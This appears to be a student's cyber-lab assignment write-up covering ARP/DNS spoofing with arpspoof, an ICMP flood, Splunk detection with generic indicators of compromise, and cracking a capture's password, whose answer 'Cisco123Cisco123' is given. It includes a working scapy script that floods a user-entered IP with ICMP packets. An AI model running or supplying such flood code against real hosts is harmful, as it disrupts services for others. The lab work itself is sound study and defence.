# Implementation of Arpspoof tool and Splunk SIEM Tool with cracking password
## Use the arpspoof tool to perform the following attacks [10 Marks]
### a. Use ARP packets to perform the DNS spoofing attack. Whatever the website the user types, it should navigate to http://testphp.vulnweb.com/login.php as a part of the attack.

```victim```

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/e1833061-afd9-46f7-a107-a0d54f4c52f0)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/70bac4d0-3157-4115-a32f-f865dca42557)

Kali default gateway

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/2f745685-e631-4925-9b3c-85657e52a665)

Arp Spoof Started

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/5bf90c38-18b1-4bed-b861-e91ae2b55725)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/caaffb1b-9ccd-4cd7-9167-ac67c3a4adf0)

Dns Spoof Host

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/eeb32b67-08a5-431f-8c68-21933fccec97)

### b. Use ICMP Packets to perform only DDOS attacks over the victim.

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/2841ce9f-f3b8-4a91-a163-f31e863d5abf)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/4b3c1ac8-48dd-44e5-a5e2-9eba06cdb97d)

```
from scapy.all import *

# Function to send ICMP packets
def send_icmp_packet(dst_ip):
    icmp_packet = IP(dst=dst_ip)/ICMP()
    send(icmp_packet, loop=True, verbose=False)

# Main function
def main():
    target_ip = input("Enter the target IP address: ")
    while True:
        send_icmp_packet(target_ip)

if __name__ == "__main__":
    main()
```


DDOS Attack is performed

## 2. Use Splunk to answer the following questions:
### a. Capture these above attacks using Splunk in an active or passive method. (10 Marks)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/a11334b3-482f-42ee-8465-92f17cde4169)

### b. Identify and Analyse the Indicator of Compromise for the attack. (5 Marks)

-An Indicator of Compromise (IoC) is any piece of evidence or anomaly that suggests a network intrusion or security breach has occurred. IoCs can take various forms, including:

* File Hashes: Hash values of known malicious files or executables found on systems.
* IP Addresses: IP addresses associated with malicious activity, such as command and control servers or sources of malicious traffic.
* Domain Names: Domain names linked to malicious activities, phishing campaigns, or hosting malicious content.
* URLs: URLs used in phishing emails or websites hosting exploit kits or malware payloads.
* File Paths: Unusual file paths or directories commonly used by malware for persistence or data exfiltration.
* Network Traffic Patterns: Anomalous network traffic, such as unusual spikes in DNS queries, connections to known malicious IP addresses, or unexpected outbound traffic.
* System Logs: Suspicious entries in system logs, including failed login attempts, privilege escalations, or unusual system activities.

-For DNS Spoofing Attack IOC can be :

* DNS Log Analysis and DNS Traffic Analysis
* File Hash, Suspicious IP Address and anamoulous Login Activity

### c. Explore and create an Alert for similar attacks in the Future. (5 Marks)

-We should create an alert to monitor such type of events when encountered in future.


* first selecting due to which incident the attack is generated
* Select Monitoring tool
* Create alerts.
* Test the alerts
* Fine- Tuning the alert
* Document the alert rules which are craftes
* Continuous Improvement.

## 3. Use the given PCAP file to analyse and answer the following questions:

### a. Decrypt the traffic by cracking the password using appropriate tools and techniques. It is a must to mention briefly your method of cracking the password in the documentation. [HINT: password length – 16, Capital letter – 2, numerals – 6, It is a repetition of the same word as [CyberCyber].[6 Marks]

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/4890a082-f57e-4a6a-9c24-931b1551edee)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/59aa869f-bcd8-42d0-b45a-5a3ce3280983)

Change the .cap file to .pcap file to run in wireshark
![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/75af5521-0aca-415f-a007-5685077fdfed)

-Password cracked ```Cisco123Cisco123```

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/d3a93441-2716-49bb-8406-6d7868fe2c73)




